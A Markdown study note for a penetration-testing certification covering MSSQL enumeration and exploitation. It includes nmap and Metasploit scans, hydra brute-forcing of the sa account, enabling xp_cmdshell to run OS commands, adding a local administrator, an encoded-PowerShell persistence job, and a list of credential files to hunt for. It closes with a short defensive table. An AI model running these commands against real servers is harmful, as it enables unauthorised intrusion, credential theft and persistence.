```markdown
---
tags:
  - cpts
  - penetration-testing
  - mssql-enumeration
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# MSSQL Enumeration

> **🎯 Objective:** Learn to enumerate and exploit Microsoft SQL Server (MSSQL) instances.

---

## 📋 Overview

Microsoft SQL (MSSQL) is a closed-source relational database management system primarily designed for Windows, but also available on Linux/MacOS. It is widely used in environments that leverage the .NET framework due to its strong native support.

**Key Characteristics:**
- **Port 1433**: Default MSSQL port
- **Authentication**: Supports both Windows Authentication and SQL Server Authentication
- **Default Instance**: MSSQLSERVER
- **Protocol**: Tabular Data Stream (TDS)
- **Platform**: Primarily Windows, but also available on Linux/MacOS

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
sudo nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER -sV -p 1433 target
```

### Service-Specific Enumeration
```bash
# Use Metasploit auxiliary scanner
msf6 > use auxiliary/scanner/mssql/mssql_ping
msf6 auxiliary(scanner/mssql/mssql_ping) > set rhosts target
msf6 auxiliary(scanner/mssql/mssql_ping) > run

# Connect using mssqlclient.py with Windows authentication
python3 mssqlclient.py Administrator@target -windows-auth
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| No encryption | Data interception and tampering | High |
| Self-signed certificates | Spoofing attacks | Medium |
| Named pipes enabled | Additional attack surface | Medium |
| Default SA credentials | Weak or unchanged passwords | Critical |
| SA account enabled | Unauthorized access to admin privileges | High |

### Misconfiguration Checklist
- [ ] No encryption enforced by default
- [ ] Self-signed certificates used for SSL/TLS
- [ ] Named pipes enabled on the server
- [ ] Default SA account not disabled

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Credential-based Access
```bash
# Brute force SA account
hydra -l sa -P passwords.txt mssql://target

# Password spraying
crackmapexec mssql target -u users.txt -p passwords.txt
```

### Attack Vector 2: Command Execution
```bash
# Enable xp_cmdshell
SQL> EXEC sp_configure 'show advanced options', 1;
SQL> RECONFIGURE;
SQL> EXEC sp_configure 'xp_cmdshell', 1;
SQL> RECONFIGURE;

# Execute commands
SQL> EXEC xp_cmdshell 'whoami';
```

### Attack Vector 3: Data Extraction
```bash
# Extract sensitive data
SQL> SELECT * FROM sys.sql_logins;

# Access system databases
SQL> USE master;
SQL> SELECT * FROM sys.server_principals;
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use xp_cmdshell for privilege escalation
SQL> EXEC sp_configure 'show advanced options', 1;
SQL> RECONFIGURE;
SQL> EXEC sp_configure 'xp_cmdshell', 1;
SQL> RECONFIGURE;

# Execute commands to escalate privileges
SQL> EXEC xp_cmdshell 'net localgroup administrators user /add';
```

### Persistence & Lateral Movement
```bash
# Create a scheduled task for persistence
SQL> USE msdb;
SQL> INSERT INTO sysjobsteps (job_id, step_id, command) VALUES ('{guid}', 1, 'powershell.exe -noP -sta -w 1 -enc {encoded_command}');
```

---

## 🗺️ Exam Mental Model

```text
MSSQL Enumeration -> Discovery & Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] MSSQL Rule of Thumb
> Always check for default SA credentials and enable encryption.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Credential-based access | Monitor failed login attempts | Disable SA account, enforce strong passwords |
| Command execution | Enable auditing on xp_cmdshell | Disable xp_cmdshell |
| Data extraction | Regularly audit database permissions | Implement least privilege |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. MSSQL runs on port 1433 by default.
> 2. Use nmap scripts and Metasploit modules for initial reconnaissance.
> 3. Common misconfigurations include no encryption, self-signed certificates, and enabled SA account.

---

## 🔗 Related Topics

- [[sql-injection]]
- [[windows-authentication]]
- [[encryption]]

---

## 🧪 Practice

- [ ] HTB Room: MSSQL Enumeration
- [ ] CTF Challenge: MSSQL Privilege Escalation
- [ ] Reproduce exploit manually without tools
```